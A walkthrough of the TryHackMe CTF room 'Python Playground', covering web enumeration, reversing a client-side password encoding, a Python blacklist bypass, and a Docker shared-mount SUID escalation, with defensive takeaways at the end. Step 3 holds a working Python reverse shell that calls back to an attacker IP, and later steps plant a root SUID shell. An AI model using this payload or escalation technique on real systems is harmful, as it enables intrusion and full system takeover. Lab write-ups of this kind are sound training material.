# Python Playground

![103 Python Playground](../assets/pythonplayground.jpg)

- **Room:** https://tryhackme.com/room/pythonplayground
- **Difficulty:** Hard
- **Duration:** 120 min
- **Type:** CTF — single vulnerable Linux machine with a Python code-execution panel inside a Docker container, plus a host user reached over SSH; three flags
- **Creator:** deltatemporal (walkthrough attribution; not verified on the official room card)
- **Official description:** "Be creative!"

## Learning objectives

- Enumerate a web service and discover hidden `.html` pages with directory brute forcing.
- Read client-side JavaScript in page source and recognise a reversible encoding masquerading as a password hash.
- Reverse a custom encoding by inverting its helper functions (or by mapping each input character to its encoded output).
- Bypass a naive Python blacklist that blocks `import ` (with a trailing space) and `exec`, using the `__import__` built-in instead.
- Get a reverse shell from a web code-execution panel and recognise that root inside a Docker container is not root on the host.
- Reuse recovered credentials over SSH to reach a host user account.
- Identify a directory shared between a container and its host (`/mnt/log` in the container, `/var/log` on the host) and abuse it to plant a root-owned SUID binary.
- Escalate from the host user to host root with that SUID binary.

## Tools used

OpenVPN (or AttackBox), Nmap, Gobuster (or dirb/ffuf/feroxbuster) with the `.html` extension, a web browser with view-source, Python 3 for reversing the encoding and for the reverse shell, Netcat for the listener, SSH, and standard Linux commands (`id`, `ls -la`, `cat`, `find`, `mount`, `cp`, `chmod`). LinPEAS is optional for spotting the shared mount.

## Diagrams

### The attack chain — encoding, blacklist bypass, shared mount

```mermaid
flowchart LR
    A[Nmap<br/>22 SSH / 80 HTTP] --> B[Gobuster -x html<br/>/admin.html]
    B --> C[View source<br/>client-side encoding<br/>+ encoded password]
    C --> D[Reverse encoding<br/>connor password]
    C --> E[super-secret-admin-<br/>testing-panel.html]
    E --> F[Blacklist blocks<br/>import + exec]
    F --> G[__import__ bypass<br/>reverse shell]
    G --> H[root in Docker<br/>flag1.txt]
    D --> I[SSH connor<br/>flag2.txt]
    H --> J[/mnt/log shared<br/>with host /var/log]
    J --> K[Plant SUID shell<br/>as container root]
    I --> L[Run /var/log/sh -p<br/>host root]
    K --> L
    L --> M[flag3.txt]
```

*Diagram: neither shell alone is enough — the container shell can write as root into a shared directory, and the SSH shell can execute what was planted there. Diagram created for this writeup.*

### Why the two shells must be combined

```mermaid
flowchart TD
    A[Container root shell] --> B[Can write root-owned<br/>files to /mnt/log]
    A --> C[Cannot see host<br/>flag3.txt]
    D[Host user connor] --> E[Can execute files<br/>in /var/log]
    D --> F[Cannot write<br/>root-owned SUID files]
    B --> G[SUID shell appears<br/>on host as /var/log/sh]
    E --> G
    G --> H[Host root shell]
```

*Diagram: the shared log mount is the bridge — write privilege on one side, execute access on the other. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/AttackBox IP. Only scan targets you are authorised to test.

### 1. Reconnaissance

```bash
nmap -sC -sV -Pn <TARGET_IP>
```

Only two services are open: 22/tcp SSH (OpenSSH on Ubuntu) and 80/tcp HTTP (a Node.js Express app). The website looks like a simple login/sign-up page, and every page ends in `.html`, so enumerate with that extension:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt -x html
# /admin.html
```

`/admin.html` is a login form that names its user: **Connor**. That username matters twice — once for the password below, and again for SSH.

### 2. Reverse the client-side "hash" — connor's password

View the source of `/admin.html`. The login check runs entirely in the browser: JavaScript helper functions (`string_to_int_array` / `int_array_to_text` and their counterparts) transform the typed password through several encoding rounds and compare it against an encoded value embedded in the page.

This is not a hash. A real password hash is one-way and fixed-length; here the output length grows in proportion to the input length (about four times longer), which means no information is destroyed — the transform is reversible, and both the algorithm and the encoded password are handed to every visitor.

Two equivalent ways to reverse it:

- **Invert the functions:** write the inverse of each helper and apply them in reverse order to the embedded value, e.g. conceptually `rev_str_to_int(rev_int_to_str(rev_str_to_int(rev_int_to_str(encoded))))`.
- **Character mapping:** feed the page's own encoding function one known character at a time (for example the printable ASCII set in order), record what each character encodes to, then decode the embedded value block by block.

Either way you recover connor's plaintext password: `spaghetti1245`. Keep it — it is also his SSH password. (Logging in as `connor` redirects to the testing panel in the next step, although that panel turns out to be reachable directly without authenticating.)

### 3. The Python panel and the blacklist

Browse to the panel the login points at:

```text
http://<TARGET_IP>/super-secret-admin-testing-panel.html
```

It accepts Python code and runs it server-side. A textbook reverse shell fails with "Security threat detected!" — the server blacklists dangerous strings, including `import ` (note the trailing space) and `exec`.

The flaw is in that trailing space: the filter looks for the keyword form `import `, but Python also exposes importing as a built-in function, `__import__`, which never contains the substring `import ` (it is followed by `__`, not a space). So load modules through the built-in instead:

```python
socket = __import__("socket")
subprocess = __import__("subprocess")
os = __import__("os")
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("<ATTACKER_IP>", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
```

Start a listener first, then submit the code:

```bash
nc -lvnp 4444
```

### 4. Flag 1 — root, but only inside a container

```bash
id
# uid=0(root) ...
ls -la
cat flag1.txt
```

You are root — but check for container markers (`/.dockerenv`, the mount table, a minimal filesystem) and the catch appears: this shell is root **inside a Docker container**, not on the host. The first flag is here, so take it, but host root needs another route.

**Answer — flag 1: Verify in lab** (value not reproduced here; read it in the container shell with `cat flag1.txt` — if you have changed directory, locate it first with `find / -name 'flag1.txt' 2>/dev/null` and `cat` the path it prints).

### 5. Flag 2 — SSH as connor

The password reversed in step 2 is a real host credential:

```bash
ssh connor@<TARGET_IP>
# password: spaghetti1245
id
ls -la
cat ~/flag2.txt
```

This shell is an unprivileged user, but it is on the **host** — the half of the puzzle the container shell lacks.

**Answer — flag 2: Verify in lab** (value not reproduced here; read it in the SSH session with `cat ~/flag2.txt` — if it is not in the home directory, locate it with `find / -name 'flag2.txt' 2>/dev/null` and `cat` the path it prints).

### 6. Flag 3 — the shared log mount and a planted SUID shell

Neither shell wins alone: container root cannot see the host flag, and connor cannot write root-owned files. Enumerate mounts in the container shell (LinPEAS flags this too):

```bash
mount
ls -la /mnt/log
```

`/mnt/log` inside the container is a bind mount of the host's `/var/log`. Prove it by dropping a uniquely named file in the container and finding it from the SSH session:

```bash
# container shell
touch /mnt/log/probe12345.txt
# connor SSH session
find / -name 'probe12345.txt' 2>/dev/null
# /var/log/probe12345.txt
```

Because you write into that directory as container root, files you place there are owned by root on the host. Copy a shell in and set its SUID bit from the container side:

```bash
# container shell
cp /bin/sh /mnt/log/sh
chmod +s /mnt/log/sh
ls -la /mnt/log/sh
# -rwsr-sr-x ... root ... sh
```

Then execute it from the host side as connor. The `-p` flag stops `sh` from dropping its effective privileges, so the shell keeps root:

```bash
# connor SSH session
/var/log/sh -p
id
# uid=1000(connor) ... euid=0(root) ...
cat /root/flag3.txt
```

(A compiled variant works the same way: build a small C program that calls `setuid(0)` and execs `/bin/sh`, place it in `/mnt/log`, `chmod +s` it in the container, and run it from `/var/log` as connor.)

**Answer — flag 3: Verify in lab** (value not reproduced here; read it in the host root shell with `cat /root/flag3.txt` — if that path is empty, locate it with `find / -name 'flag3.txt' 2>/dev/null` and `cat` the path it prints).

> **Alternative note (single-source, not the main route):** one walkthrough reports that the host's `sudo` is also vulnerable to Baron Samedit (CVE-2021-3156), giving host root directly from connor's SSH session without the shared-mount trick. This was not corroborated by the other walkthroughs, which all use the `/mnt/log` SUID route above, so treat the sudo route as unverified and prefer the mount method.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Flag 1 | Verify in lab — in the container reverse shell: `cat flag1.txt` (locate first with `find / -name 'flag1.txt' 2>/dev/null` if needed) |
| 1 | Flag 2 | Verify in lab — in the SSH session as connor: `cat ~/flag2.txt` (locate first with `find / -name 'flag2.txt' 2>/dev/null` if needed) |
| 1 | Flag 3 | Verify in lab — in the host root shell from `/var/log/sh -p`: `cat /root/flag3.txt` (locate first with `find / -name 'flag3.txt' 2>/dev/null` if needed) |

Note: 3 entries — the room is a single task asking for the three flags, and all three flag values are deliberately not reproduced here; each is marked "Verify in lab" with the exact command that reads it. Verification: slug `pythonplayground`, Hard, 120 min verified against Bharat's completed-list card (this overrides any different difficulty/duration in older walkthroughs). The route is corroborated by multiple public walkthroughs: only SSH (22) and HTTP (80, Node.js Express) open; `/admin.html` found by enumerating with the `.html` extension; the login's client-side encoding is reversible and yields connor's password `spaghetti1245`, which is reused for SSH; the code panel at `/super-secret-admin-testing-panel.html` is reachable without authentication and its blacklist blocks `import ` (with trailing space) and `exec`, bypassed with `__import__`; the reverse shell is root inside a Docker container holding flag 1; connor's SSH session holds flag 2; and `/mnt/log` in the container is the host's `/var/log`, so a SUID shell planted as container root and run as `/var/log/sh -p` by connor gives host root and flag 3. Caveats: creator deltatemporal is walkthrough attribution only; the Baron Samedit (CVE-2021-3156) sudo route from connor is reported by a single walkthrough and is noted above as an unverified alternative, not the main route; exact flag file locations should be confirmed with the `find` commands given if a `cat` path comes up empty.

## Key takeaways

- **Client-side checks protect nothing.** The login "hash" ran in the browser with the encoded password in the page source — anyone could read and reverse it.
- **Encoding is not hashing.** If output length scales with input length, information is preserved and the transform can be inverted; real password storage needs a salted, one-way, slow hash verified server-side.
- **Blacklists fail on spelling.** Blocking `import ` (with a space) left `__import__` untouched; never execute user-supplied code, and if you must, sandbox it properly instead of filtering strings.
- **Unauthenticated admin panels are a gift.** The testing panel needed no login at all — authentication must be enforced server-side on every route.
- **Container root is not host root.** The reverse shell's uid 0 was confined to Docker; always check whether you are in a container before celebrating.
- **Shared mounts break container isolation.** A writable bind mount (`/mnt/log` ↔ host `/var/log`) let container root plant a root-owned SUID binary on the host — mount shared directories read-only, or with `nosuid`, and never share writable host paths with untrusted containers.
- **Credential reuse chains attacks.** The web password was also the SSH password; unique passwords per service would have cut the chain in half.
- **Combine footholds.** The intended solve pieces two half-shells together — write-as-root in the container, execute-as-user on the host.

## Sources

- Official room: https://tryhackme.com/room/pythonplayground
